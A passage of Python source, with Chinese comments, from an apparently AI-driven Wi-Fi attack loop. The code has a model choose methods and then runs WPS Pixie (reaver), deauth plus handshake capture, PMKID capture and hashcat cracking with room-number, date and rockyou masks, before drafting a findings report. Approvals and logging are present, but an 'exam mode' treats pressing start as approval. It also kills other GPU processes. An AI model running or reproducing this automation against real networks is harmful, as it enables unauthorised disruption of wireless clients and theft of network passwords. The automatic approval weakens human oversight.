        target = self._require_locked_target()
        approval = {"actor": actor or "operator",
                    "serial": self.state["serial"],
                    "bssid": target["bssid"], "ssid": target["ssid"],
                    "approved_at": now_iso()}
        self.state["approved"] = approval
        self._set_step("approve", "已批准一次")
        self._append_log("approve", mode=self._mode_str(),
                         **{k: v for k, v in approval.items()})
        return approval

    def _ensure_exam_approval(self) -> dict:
        """考试模式的批准：点开始即批准。只在 run() 开头调一次；
        已有批准时不再重复记。serial 如实写 exam-mode。"""
        if self.state.get("approved"):
            return self.state["approved"]
        target = self._require_locked_target()
        approval = {"actor": "operator", "serial": EXAM_SERIAL,
                    "bssid": target["bssid"], "ssid": target["ssid"],
                    "approved_at": now_iso(), "mode": "exam",
                    "note": "考试模式：选目标 + 点开始即批准"}
        self.state["approved"] = approval
        self._set_step("approve", "已批准（考试模式）")
        self._append_log("approve", **approval)
        return approval

    def reset(self) -> dict:
        """清掉本轮内存状态（快照本身在 wifi_integration 的状态文件
        里，按原规则：换目标要结束会话、用新码重开一场）。"""
        self._stop.clear()
        self._cracked_psk = None
        self._run_id = f"{int(time.time())}"
        self.state = self._fresh_state()
        self._save_state()
        return {"reset": True}

    def _reset_round(self, keep_target: bool = True) -> None:
        """考试模式换轮（v0.4.19）：上一轮已结束，再跑一轮。

        根因：循环对象在界面里只建一次、一直复用，state 里的
        step 停在 done/stopped 不动；run() 见了就拒，还说“用新码
        重开一场”——考试模式根本没有码。keep_target=True 时保留
        锁定目标（同一目标可再跑一轮）；False 时连目标/快照一起
        清（lock_target 换目标时用，旧快照作废）。职业模式绝不
        走这里（一码一场，快照不可改，原规则不变）。"""
        self._stop.clear()
        self._cracked_psk = None
        self._run_id = f"{int(time.time())}"
        target = self.state.get("target") if keep_target else None
        snapshot_hash = (self.state.get("snapshot_hash")
                         if keep_target else "")
        self.state = self._fresh_state()
        self.state["target"] = target
        self.state["snapshot_hash"] = snapshot_hash
        self._save_state()
    # -- AI 步骤 ---------------------------------------------------------------
    def diagnose(self, state: dict | None = None) -> dict:
        """AI 诊断：真问模型；模型不在用规则兜底（来源标明），
        兜底仍给出下一步，循环继续。"""
        self._require_approved()
        self._set_step("diagnose", "AI 诊断中")
        ai = self._ai()
        target = self._require_locked_target()
        live = dict(state or {})
        live.setdefault("aps", 1)
        live.setdefault("wifi", "已找到" if self._chains() is not None
                        else "链模块不在场")
        res = ai.diagnose(live)
        self.state["diagnosis"] = {"source": res.get("source", ""),
                                   "text": res.get("text", "")}
        self._save_state()
        self._append_log("diagnose", source=res.get("source", ""),
                         target=target["bssid"],
                         note=res.get("note", ""))
        return res

    def _fast_order(self) -> list[str]:
        """本轮快速通道的完整顺序：WPS -> 门牌号/日期掩码（有事实
        才进）-> 握手字典 -> PMKID。rules 约 38 分钟，超 8 分钟
        窗口，只在显式开启时才进（在握手字典之后、PMKID 之前）。"""
        target = self.state.get("target") or {}
        order = ["wps"]
        if (target.get("room") or "").strip():
            order.append("room_mask")
        if (target.get("date_hint") or "").strip():
            order.append("date_mask")
        order.append("handshake")
        if self._rules_enabled:
            order.append("rules")
        order.append("pmkid")
        return order

    def _order_from_ai(self, attempt: str) -> list[str]:
        """AI 选中的尝试排到最前，后面仍按快速通道顺序。AI 选的
        方法本轮跑不了（比如没门牌号却选了 room_mask）时，回落
        到完整快速通道，不编方法。"""
        fast = self._fast_order()
        if attempt in fast:
            return fast[fast.index(attempt):]
        return fast

    def select_method(self) -> dict:
        """AI 选方法：知识库先行，模型在允许列表里选。模型不可用
        就不选——不编方法，改走固定尝试顺序并如实记一笔。
        目标事实（门牌号、日期线索）一起传给模型：有门牌号优先
        room_mask，有日期线索优先 date_mask；选中的方法排到最前，
        其余按快速通道顺序跟在后面。"""
        self._require_approved()
        self._set_step("select_method", "AI 选方法中")
        ai = self._ai()
        target = self._require_locked_target()
        query = f"{target['ssid'] or target['bssid']} WPS"
        res = ai.select_method(query, room=target.get("room", ""),
                               date_hint=target.get("date_hint", ""))
        method = res.get("method")
        attempt = METHOD_START.get(method or "")
        fast = self._fast_order()
        if res.get("ok") and attempt and attempt in fast:
            order = fast[fast.index(attempt):]
            note = ""
        else:
            order = fast
            if res.get("ok") and attempt:
                note = (f"AI 选了 {method}，但本轮没有对应事实"
                        "（缺门牌号或日期线索），改走快速通道")
            else:
                note = (res.get("note") or "模型没在允许列表里选方法")
            self._append_log("select_method_fallback", target=target["bssid"],
                             ai_method=method or "", note=note,
                             order=list(order))
        self.state["method"] = method or ""
        self.state["attempt_order"] = list(order)
        self._save_state()
        self._append_log("select_method", target=target["bssid"],
                         kb_hits=len(res.get("kb_hits") or []),
                         ai_method=method or "",
                         source=res.get("source", ""),
                         order=list(order), note=note)
        return {"method": method, "order": list(order),
                "kb_hits": res.get("kb_hits") or [],
                "source": res.get("source", ""), "note": note,
                "text": res.get("text", "")}

    # -- 执行 -------------------------------------------------------------------
    def _evidence_path(self, method: str) -> Path:
        self.evidence_dir.mkdir(parents=True, exist_ok=True)
        return self.evidence_dir / f"WIFI-AUTO-{self._run_id}-{method}.log"

    def _new_runner(self, log_path: Path):
        """造一个 ChainRunner：输出先过红线再写证据文件（无 PIN/PSK）。"""
        chains = self._chains()
        if chains is None:
            return None

        def log_cb(line: str) -> None:
            redacted = _redact_chain_line(line, chains)
            with open(log_path, "a", encoding="utf-8") as fh:
                fh.write(redacted + "\n")

        runner = chains.ChainRunner(log_cb=log_cb)
        return runner

    def _record_attempt(self, method: str, *, executed: bool,
                        success: bool, reason: str,
                        evidence: str = "", task_id=None) -> dict:
        attempt = {"method": method, "method_name": METHOD_NAMES[method],
                   "executed": executed, "success": success,
                   "reason": reason, "evidence_location": evidence,
                   "task_id": task_id, "at": now_iso()}
        self.state["attempts"].append(attempt)
        self._save_state()
        self._append_log("attempt", method=method, executed=executed,
                         success=success, reason=reason,
                         evidence_location=evidence)
        return attempt

    def _task_create(self, method: str) -> int | None:
        """任务进仪表盘同一个任务队列（在场时）；不在场就不建。"""
        if self._task_sink is None:
            return None
        target = self._require_locked_target()
        try:
            return self._task_sink.create_task(
                target["ssid"], target["bssid"],
                str(target["channel"]), METHOD_NAMES[method])
        except Exception:
            return None

    def _task_transition(self, tid, status: str, **kw) -> None:
        if self._task_sink is None or tid is None:
            return
        try:
            self._task_sink.transition(tid, status, **kw)
        except Exception:
            pass

    def _switch_channel(self) -> tuple[bool, str]:
        """换信道：验证不过不盲跑（与仪表盘同一条规则）。"""
        target = self._require_locked_target()
        nic = self._nic()
        if nic is None:
            return False, "nic 模块不在场，换信道做不了"
        try:
            ch = int(target["channel"])
        except (TypeError, ValueError):
            return False, f"目标信道不对：{target['channel']!r}"
        ok, reason = nic.switch_channel(ch, "wlan1mon", "wlan1")
        self._append_log("switch_channel", channel=ch, ok=ok,
                         reason=reason)
        return ok, reason

    def _free_gpu_for_hashcat(self) -> tuple[bool, str]:
        """跑 hashcat 前腾显存：停 Ollama 模型 + 停 Strata，再查空闲。

        全部 best-effort：哪个工具不在场就跳过那一步，不因此
        拒绝；只有 nvidia-smi 在场且空闲显存明确不足时才拒绝，
        免得 hashcat 白白 rc=255。返回 (ok, 说明)，记一笔日志。
        演练模式不调这个函数（execute 里干脆不走到链）。
        """
        stopped_ollama = False
        stopped_strata = False
        try:
            r = subprocess.run(
                ["ollama", "stop", "local"], timeout=30,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            stopped_ollama = r.returncode == 0
        except Exception:
            pass
        try:
            r = subprocess.run(
                ["pkill", "-x", "strata-host"], timeout=10,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            stopped_strata = r.returncode == 0
        except Exception:
            pass
        free_mib = None
        try:
            r = subprocess.run(
                ["nvidia-smi", "--query-gpu=memory.free",
                 "--format=csv,noheader,nounits"],
                timeout=15, capture_output=True, text=True)
            if r.returncode == 0:
                free_mib = int(r.stdout.strip().splitlines()[0])
        except Exception:
            free_mib = None
        self._append_log("gpu_free", stopped_ollama=stopped_ollama,
                         stopped_strata=stopped_strata,
                         free_mib=free_mib)
        if free_mib is not None and free_mib < MIN_FREE_VRAM_MIB:
            return False, (
                f"显存空闲只有 {free_mib} MiB（要 {MIN_FREE_VRAM_MIB}），"
                "模型服务没放干净，hashcat 不跑，免得 rc=255")
        note = "显存已腾"
        if free_mib is not None:
            note += f"（空闲 {free_mib} MiB）"
        if stopped_strata:
            note += "；Strata 已停，需手工重起"
        return True, note

    def _run_hashcat(self, tid, hc22000: str, runner, label: str) -> tuple[bool, str]:
        """与仪表盘 _run_hashcat 同一套判定：词表缺失先停；
        破解看 Recovered / 破解行 / Status Cracked；超时、非零 rc、
        穷举分开记。PSK 只活内存，不进日志与状态。
        跑之前先腾显存（2026-12-01 真机教训：不腾就 rc=255）。"""
        chains = self._chains()
        if not os.path.exists(chains.WORDLIST):
            return False, "词表缺失：~/sage.policy.txt 不存在，无法跑 hashcat"
        return self._run_hashcat_cmd(
            tid, hc22000, runner, label, chains.hashcat_command(hc22000),
            exhausted_msg="密码不在 sage.policy.txt：不要重跑 rockyou")

    def _run_hashcat_cmd(self, tid, hc22000: str, runner, label: str,
                         cmd: list[str], *,
                         exhausted_msg: str) -> tuple[bool, str]:
        """跑一条给定的 hashcat 命令并按同一套规则判定（掩码 / 规则 /
        混合共用）。命令由调用方拼好（掩码、规则文件、日期表都在
        命令里），这里只负责腾显存、跑、判定。PSK 只活内存。"""
        chains = self._chains()
        ok, note = self._free_gpu_for_hashcat()
        if not ok:
            return False, note
        res = runner.run(cmd, timeout_s=TIMEOUT_HASHCAT,
                         parser=chains.parse_hashcat_line)
        parsed = res["parsed"]
        recovered = parsed.get("recovered") or (0, 0)
        cracked = (bool(parsed.get("psk")) or recovered[0] > 0
                   or parsed.get("status") == "Cracked")
        if cracked:
            psk = parsed.get("psk")
            if not psk:
                try:
                    show = chains.ChainRunner(log_cb=lambda line: None)
                    show_res = show.run(
                        chains.hashcat_show_command(hc22000),
                        timeout_s=60, parser=chains.parse_hashcat_line)
                    psk = show_res["parsed"].get("psk")
                except Exception:
                    pass
            if psk:
                self._cracked_psk = psk
            if tid is not None:
                try:
                    self._task_sink.update_progress(tid, progress=100.0)
                except Exception:
                    pass
            return True, f"{label} 已破解：PSK 仅内存可见"
        if res["timed_out"]:
            return False, f"{label} 超时被停止"
        rc = res.get("rc")
        if rc is not None and rc != 0:
            return False, f"{label} 失败（rc={rc}）：看证据日志"
        if parsed.get("exhausted"):
            return False, exhausted_msg
        return False, f"{label} 未破解：看证据日志"

    def _capture_handshake(self, runner, tid, tag: str) -> tuple[str | None, str]:
        """抓握手并转 .hc22000：捕获 -> deauth -> 再抓 -> 转换 -> 校验。
        与仪表盘同一套流程，握手链与掩码/规则链共用。
        返回 (hc22000 路径, '') 或 (None, 失败原因)。"""
        chains = self._chains()
        target = self._require_locked_target()
        prefix = str(self.evidence_dir / f"WIFI-AUTO-{self._run_id}-{tag}")
        runner.run(self._priv_cmd(chains.handshake_capture_command(
            str(target["channel"]), prefix, iface="wlan1mon")),
            timeout_s=TIMEOUT_CAPTURE)
        if self._stop.is_set():
            return None, "已停止：握手捕获后停下"
        deauth_cmds, backend, note = self._deauth_commands()
        self._append_log("deauth_backend", backend=backend, note=note)
        for dcmd in deauth_cmds:
            runner.run(self._priv_cmd(dcmd), timeout_s=TIMEOUT_DEAUTH)
            if self._stop.is_set():
                return None, "已停止：deauth 后停下"
        post_prefix = prefix + "-post"
        runner.run(self._priv_cmd(chains.handshake_capture_command(
            str(target["channel"]), post_prefix, iface="wlan1mon")),
            timeout_s=TIMEOUT_CAPTURE2)
        cap = _newest_cap(post_prefix) or _newest_cap(prefix)
        hc22000 = prefix + ".hc22000"
        _remove_stale_file(hc22000)
        if not cap:
            return None, "未抓到握手：确认客户端在线且有流量"
        if tid is not None:
            try:
                self._task_sink.update_progress(tid, handshake_file=cap)
            except Exception:
                pass
        if not shutil.which("hcxpcapngtool"):
            return None, "未装 hcxpcapngtool：无法把 .cap 转 .hc22000"
        conv = runner.run(
            chains.hcxpcapngtool_convert_command(cap, hc22000),
            timeout_s=TIMEOUT_CONVERT)
        if conv["timed_out"]:
            return None, "转换超时被停止：.cap 转 .hc22000 未完成"
        if conv.get("rc") not in (None, 0):
            return None, f"转换失败（rc={conv['rc']}）：看证据日志"
        if not os.path.exists(hc22000):
            return None, "转换失败：.cap 里无有效握手，未产出 .hc22000"
        check = chains.validate_handshake_file(hc22000)
        if check["checked"] and not check.get("has_handshake"):
            return None, "握手校验失败：文件无有效握手"
        if self._stop.is_set():
            return None, "已停止：hashcat 前停下"
        return hc22000, ""

    def _attempt_wps(self, tid) -> tuple[bool, str, str]:
        """WPS Pixie：reaver -K 1。PIN/PSK 过红线，不记日志。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("wps")
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            res = runner.run(
                self._priv_cmd(chains.wps_command(
                    target["bssid"], str(target["channel"]),
                    iface="wlan1mon")),
                timeout_s=TIMEOUT_WPS, parser=chains.parse_reaver_line)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass
        parsed = res["parsed"]
        if parsed.get("pin") and parsed.get("psk"):
            self._cracked_psk = parsed["psk"]
            return True, "WPS 已破解（PIN: ***）", str(ev)
        if parsed.get("locked_hint"):
            return False, "WPS 已锁定：改走握手 + hashcat", str(ev)
        if res["timed_out"]:
            return False, "WPS 超时被停止", str(ev)
        return False, "WPS 未破解：看证据日志", str(ev)

    def _attempt_handshake(self, tid) -> tuple[bool, str, str]:
        """握手 + hashcat：抓包 -> deauth -> 再抓 -> 转换 -> 校验 -> hashcat。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("handshake")
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            hc22000, reason = self._capture_handshake(runner, tid, "hs")
            if hc22000 is None:
                return False, reason, str(ev)
            ok, reason = self._run_hashcat(tid, hc22000, runner, "hashcat")
            return ok, reason, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def _attempt_room_mask(self, tid) -> tuple[bool, str, str]:
        """门牌号掩码：字母 + 已知门牌号。4 位和 5 位字母先跑（都进
        8 分钟窗口）；3 位字母只在门牌号 5 位以上时跑（否则 3+4=7 位，
        低于 WPA 8 位下限，hashcat 全拒——2026-12-01 真机验证）；
        6 位字母约 13 分钟，超窗口，默认快速通道不跑。"""
        target = self._require_locked_target()
        room = (target.get("room") or "").strip()
        ev = self._evidence_path("room_mask")
        if not room:
            return False, "没有门牌号：room_mask 跳过", str(ev)
        masks = []
        if len(room) >= 5:
            masks.append("?l?l?l" + room)
        masks.append("?l?l?l?l" + room)
        masks.append("?l?l?l?l?l" + room)
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            hc22000, reason = self._capture_handshake(runner, tid, "room-hs")
            if hc22000 is None:
                return False, reason, str(ev)
            for mask in masks:
                if self._stop.is_set():
                    return False, "已停止：掩码前停下", str(ev)
                cmd = HASHCAT_BASE + [hc22000, "-a", "3", mask, "-w", "3"]
                ok, why = self._run_hashcat_cmd(
                    tid, hc22000, runner, f"门牌号掩码 {mask}", cmd,
                    exhausted_msg=f"门牌号掩码已穷举：密码不在 {mask} 空间内")
                if ok:
                    return True, why, str(ev)
            return False, "门牌号掩码未破解：字母 + 门牌号都试过", str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def _attempt_date_mask(self, tid) -> tuple[bool, str, str]:
        """日期掩码：3 位字母 + 显式日期表（混合 -a 7）。
        纯掩码 -a 3 写不出“只含真实日期”的表，所以用 -a 7
        （掩码 ?l?l?l + 日期表）：字母在前、日期在后。日期表只含
        真实存在的日子（YYMMDD），不用 ?d×6（约 97% 是不存在的
        日期）。3 位字母 × 10 年窗口约 64M（约 2.7 分钟），× 20 年
        约 128M（约 5.4 分钟），都进 8 分钟窗口；超过 8 分钟预算
        （约 1.92 亿）就不跑，如实记一笔。"""
        target = self._require_locked_target()
        hint = (target.get("date_hint") or "").strip()
        ev = self._evidence_path("date_mask")
        window = _parse_date_hint(hint)
        if window is None:
            return False, "没有可用日期线索：date_mask 跳过", str(ev)
        dates = _date_list(*window)
        implied = 17576 * len(dates)
        if implied > EIGHT_MIN_BUDGET:
            return False, (f"日期窗口太大：{window[0]}-{window[1]} 共 "
                           f"{len(dates)} 天，3 位字母 × 日期约 {implied} 条，"
                           "超 8 分钟预算，跳过"), str(ev)
        dates_path = self.evidence_dir / f"WIFI-AUTO-{self._run_id}-dates.txt"
        self.evidence_dir.mkdir(parents=True, exist_ok=True)
        dates_path.write_text("\n".join(dates) + "\n", encoding="utf-8")
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            hc22000, reason = self._capture_handshake(runner, tid, "date-hs")
            if hc22000 is None:
                return False, reason, str(ev)
            cmd = HASHCAT_BASE + [hc22000, "-a", "7", "?l?l?l",
                                  str(dates_path), "-w", "3"]
            ok, why = self._run_hashcat_cmd(
                tid, hc22000, runner, "日期掩码", cmd,
                exhausted_msg="日期掩码已穷举：密码不在 3 位字母 + 日期表空间内")
            return ok, why, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def _rules_files(self) -> tuple[str | None, str | None, str]:
        """规则攻击要的文件：rockyou 词表 + best64 规则。缺哪个都明说。"""
        if not os.path.exists(self._rockyou_path):
            return None, None, f"规则攻击缺词表：{self._rockyou_path} 不存在"
        if not os.path.exists(self._best64_path):
            return None, None, \
                f"规则攻击缺规则文件：{self._best64_path} 不存在"
        return self._rockyou_path, self._best64_path, ""

    def _attempt_rules(self, tid) -> tuple[bool, str, str]:
        """规则攻击：rockyou + best64 规则。约 38 分钟，超 8 分钟窗口，
        只在显式开启（rules_enabled / WIFI_AUTO_RULES=1）时跑，
        永不进默认快速通道。"""
        target = self._require_locked_target()
        ev = self._evidence_path("rules")
        rockyou, rulefile, err = self._rules_files()
        if err:
            return False, err, str(ev)
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            hc22000, reason = self._capture_handshake(runner, tid, "rules-hs")
            if hc22000 is None:
                return False, reason, str(ev)
            cmd = HASHCAT_BASE + [hc22000, rockyou, "-r", rulefile,
                                  "-w", "3"]
            ok, why = self._run_hashcat_cmd(
                tid, hc22000, runner, "规则攻击", cmd,
                exhausted_msg="规则攻击已穷举：密码不在 rockyou + best64 空间内")
            return ok, why, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def _attempt_pmkid(self, tid) -> tuple[bool, str, str]:
        """PMKID：hcxdumptool 抓包 -> 转换 -> 校验 -> hashcat。

        结果显式记进 state['pmkid_result']（抓到/没抓到、证据、
        原因），report() 原样带出——是否出 PMKID 只能由抓包
        结果证明，绝不靠扫描猜测。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("pmkid")

        def note(captured: bool, reason: str) -> None:
            self.state["pmkid_result"] = {
                "captured": captured, "evidence": str(ev),
                "reason": reason, "at": now_iso()}

        ok, reason = chains.pmkid_tools_present()
        if not ok:
            note(False, f"PMKID 工具缺失：{reason}，改走握手链")
            return False, f"PMKID 工具缺失：{reason}，改走握手链", str(ev)
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            prefix = str(self.evidence_dir / f"WIFI-AUTO-{self._run_id}-pmkid")
            pcapng = prefix + ".pcapng"
            hc22000 = prefix + ".hc22000"
            _remove_stale_file(pcapng)
            _remove_stale_file(hc22000)
            runner.run(self._priv_cmd(chains.pmkid_capture_command(
                str(target["channel"]), prefix, iface="wlan1")),
                timeout_s=TIMEOUT_PMKID_CAPTURE)
            if not os.path.exists(pcapng):
                note(False, "PMKID 未抓到包：确认目标在线")
                return False, "PMKID 未抓到包：确认目标在线", str(ev)
            note(True, f"PMKID 抓到包（证据：{pcapng}）")
            conv = runner.run(
                chains.pmkid_convert_command(pcapng, hc22000),
                timeout_s=TIMEOUT_CONVERT)
            if conv["timed_out"]:
                note(True, "PMKID 转换超时被停止")
                return False, "PMKID 转换超时被停止", str(ev)
            if conv.get("rc") not in (None, 0):
                note(True, f"PMKID 转换失败（rc={conv['rc']}）：看证据日志")
                return False, f"PMKID 转换失败（rc={conv['rc']}）：看证据日志", str(ev)
            if not os.path.exists(hc22000):
                note(True, "PMKID 转换失败：无有效 PMKID")
                return False, "PMKID 转换失败：无有效 PMKID", str(ev)
            check = chains.validate_handshake_file(hc22000)
            if check["checked"] and not check.get("has_handshake"):
                note(True, "PMKID 校验失败：文件无有效 PMKID/握手")
                return False, "PMKID 校验失败：文件无有效 PMKID/握手", str(ev)
            if self._stop.is_set():
                note(True, "已停止：hashcat 前停下")
                return False, "已停止：hashcat 前停下", str(ev)
            ok, reason = self._run_hashcat(tid, hc22000, runner,
                                           "PMKID hashcat")
            note(True, reason)
            return ok, reason, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def execute(self) -> dict:
        """执行尝试：按快速通道顺序，失败就换下一个方法，破解了就停。
        一条尝试失败不停整个循环。顺序没经过 select_method 时
        用快速通道默认顺序（有门牌号/日期线索就含 room_mask /
        date_mask，rules 只在显式开启时含）。"""
        self._require_approved()
        target = self._require_locked_target()
        self._set_step("execute", "执行破解中")
        order = self.state.get("attempt_order") or self._fast_order()
        if self._chains() is None and not self.dry_run:
            raise WifiAutoLoopError(
                "链模块不在场（平台副本 vizcrack/chains.py 找不到），"
                "执行按失败关闭处理：拒绝。演练模式可先用 dry_run 看流程。")
        ok, reason = (True, "演练：不切信道") if self.dry_run \
            else self._switch_channel()
        if not ok:
            self._record_attempt(order[0], executed=False, success=False,
                                 reason=f"换信道失败：{reason}，不盲跑")
            self.state["status"] = "执行失败：换信道未过"
            self._save_state()
            return {"cracked": False, "attempts": self.state["attempts"],
                    "reason": f"换信道失败：{reason}"}
        cracked = False
        for method in order:
            if self._stop.is_set():
                self._append_log("stopped", step="execute", method=method)
                break
            self._gate_red(method)
            # room_mask / date_mask / rules 是 hashcat 的子方法，
            # wifi_integration 的允许列表里只有 hashcat，所以过
            # 校验时按 hashcat 算；循环自己的尝试记录仍写具体方法名。
            check_action = ("hashcat" if method in
                            ("room_mask", "date_mask", "rules")
                            else method)
            self._check_chain(check_action)
            if self.dry_run or self._chains() is None:
                chains = self._chains()
                cmd: list[str] = []
                if method == "room_mask":
                    room = (target.get("room") or "").strip()
                    cmd = ["hashcat", "-m", "22000", "<hc22000>", "-a", "3",
                           "?l?l?l?l" + room, "-w", "3"]
                elif method == "date_mask":
                    cmd = ["hashcat", "-m", "22000", "<hc22000>", "-a", "7",
                           "?l?l?l", "<dates.txt>", "-w", "3"]
                elif method == "rules":
                    cmd = ["hashcat", "-m", "22000", "<hc22000>",
                           self._rockyou_path, "-r", self._best64_path,
                           "-w", "3"]
                elif chains is not None:
                    if method == "wps":
                        cmd = chains.wps_command(
                            target["bssid"], str(target["channel"]))
                    elif method == "handshake":
                        cmd = chains.handshake_capture_command(
                            str(target["channel"]), "PREFIX")
                    elif method == "pmkid":
                        cmd = chains.pmkid_capture_command(
                            str(target["channel"]), "PREFIX")
                self._record_attempt(method, executed=False, success=False,
                                     reason="演练：未执行，未发包",
                                     evidence="")
                self._append_log("dry_run_attempt", method=method,
                                 command=" ".join(cmd) if cmd else method)
                continue
            tid = self._task_create(method)
            if tid is not None:
                self._task_transition(tid, "攻击中")
            try:
                if method == "wps":
                    success, reason, ev = self._attempt_wps(tid)
                elif method == "handshake":
                    success, reason, ev = self._attempt_handshake(tid)
                elif method == "room_mask":
                    success, reason, ev = self._attempt_room_mask(tid)
                elif method == "date_mask":
                    success, reason, ev = self._attempt_date_mask(tid)
                elif method == "rules":
                    success, reason, ev = self._attempt_rules(tid)
                elif method == "pmkid":
                    success, reason, ev = self._attempt_pmkid(tid)
                else:
                    success, reason, ev = False, f"未知方法 {method}，跳过", ""
            except Exception as exc:
                success, reason, ev = False, f"任务异常：{exc!r}", ""
            self._record_attempt(method, executed=True, success=success,
                                 reason=reason, evidence=ev, task_id=tid)
            if tid is not None:
                self._task_transition(
                    tid, "已破解" if success else "失败",
                    note=reason if not success else f"{METHOD_NAMES[method]} 已破解")
            if success:
                cracked = True
                break
        self.state["status"] = ("已破解" if cracked else "已完成（未破解）")
        self._save_state()
        return {"cracked": cracked, "attempts": self.state["attempts"]}

    # -- 报告 -------------------------------------------------------------------
    def report(self) -> dict:
        """报告草稿：只取已确认发现；CVSS/CWE 待人工评定——草稿里
        明写这一点，正式报告前须人工评定，绝不编一个向量冒充。"""
        self._require_approved()
        self._set_step("report", "写报告草稿中")
        target = self._require_locked_target()
        findings: list[dict] = []
        for att in self.state.get("attempts", []):
            if not att.get("success"):
                continue
            method = att["method"]
            fix = {
                "wps": "关闭目标 AP 的 WPS，或换不支持 Pixie 攻击的实现；"
                       "已泄露的 PIN 作废。",
                "handshake": "把口令换成不在常用词表里的强口令；"
                            "口令长度与随机性以复核为准。",
                "pmkid": "把口令换成不在常用词表里的强口令；"
                        "检查 PMKID 暴露面。",
                "room_mask": "把口令换成不在常用词表里的强口令；"
                            "门牌号规律已被针对，换口令时不要再用门牌号。",
                "date_mask": "把口令换成不在常用词表里的强口令；"
                            "不要再用日期作口令。",
                "rules": "把口令换成不在常用词表里的强口令；"
                         "规则攻击已证明弱口令可被变形猜中。",
            }[method]
            findings.append({
                "finding_id": f"F-AUTO-{len(findings) + 1:03d}",
                "title": f"{METHOD_NAMES[method]} 已破解："
                         f"{target['ssid']}（{target['bssid']}）",
                "severity": "高", "cvss": "待人工评定",
                "cwe": "待人工评定", "assets": [target["ssid"]],
                "status": "已确认",
                "description": f"自主循环以{METHOD_NAMES[method]} "
                               f"在锁定目标上验证出弱点：{att['reason']}。",
                "impact": "同一信道内可冒用该 AP 身份接入内网，"
                          "后续影响以人工复核为准。",
                "reproduce_steps": f"自主循环 {method} 链："
                                   f"证据见 {att['evidence_location'] or '无'}。",
                "fix": fix,
                "evidence_location": att["evidence_location"] or "无",
                "audit_seq": str(self.log_records()[-1]["seq"])
                if self.log_records() else "",
            })
        self.state["findings"] = findings
        self._save_state()
        ai = self._ai()
        res = ai.draft_report_section(findings)
        self.state["excluded"] = res.get("excluded", [])
        self.state["report"] = {"ok": res.get("ok", False),
                                "source": res.get("source", ""),
                                "text": res.get("text", ""),
                                "note": res.get("note", ""),
                                # PMKID 结果原样带出（抓到/没抓到、
                                # 证据、原因）；本轮没跑 PMKID 时是 None。
                                "pmkid": self.state.get("pmkid_result")}
        self._save_state()
        self._append_log("report", usable=len(findings),
                         excluded=len(res.get("excluded", [])),
                         source=res.get("source", ""),
                         cvss_pending=True)
        return self.state["report"]

    # -- 主驱动 -------------------------------------------------------------------
    def run(self, state: dict | None = None) -> dict:
        """跑完一轮：诊断 -> 选方法 -> 执行 -> 报告。步骤之间查停止标志。
        考试模式：不要求登记序号与一次批准，点开始即批准
        （_ensure_exam_approval）；其余门一个不少。换轮检查放最前：
        考试模式上一轮已结束时先重置（批准随之重建），再过目标与
        批准门；否则重置会清掉已过的批准，diagnose 再查就撞墙。"""
        self._require_not_locked()
        if self.state.get("step") in ("done", "stopped", "refused"):
            if self._exam_mode_now():
                # 考试模式没有会话/注册码：上一轮结束即可再跑一轮，
                # 保留锁定目标（同一目标可再跑；换目标走 lock_target）。
                self._reset_round(keep_target=True)
                self._append_log("round_reset", mode="exam",
                                 note="考试模式：上一轮已结束，开始新一轮")
            else:
                raise WifiAutoLoopError(
                    "本轮已跑完或已停：换目标要结束会话、用新码重开一场。")
        self._require_locked_target()
        if self._exam_mode_now():
            self._ensure_exam_approval()
        else:
            self._require_session()
        self._require_approved()
        try:
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止。")
            self.diagnose(state)
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：诊断后停下。")
            self.select_method()
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：选方法后停下。")
            result = self.execute()
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：执行后停下。")
            rep = self.report()
            self._set_step("done", "已完成" if result["cracked"]
                           else "已完成（未破解）")
            self._append_log("run_done", cracked=result["cracked"],
                             report_ok=rep.get("ok", False),
                             mode=self._mode_str())
            return {"cracked": result["cracked"],
                    "attempts": self.state["attempts"],
                    "report": rep, "status": self.state["status"]}
        except WifiAutoLoopError as exc:
            if self._stop.is_set():
                self._set_step(self.state.get("step", ""), "已停止")
                self._append_log("run_stopped", reason=str(exc),
                                 mode=self._mode_str())
                return {"cracked": False, "attempts": self.state["attempts"],
                        "report": None, "status": "已停止",
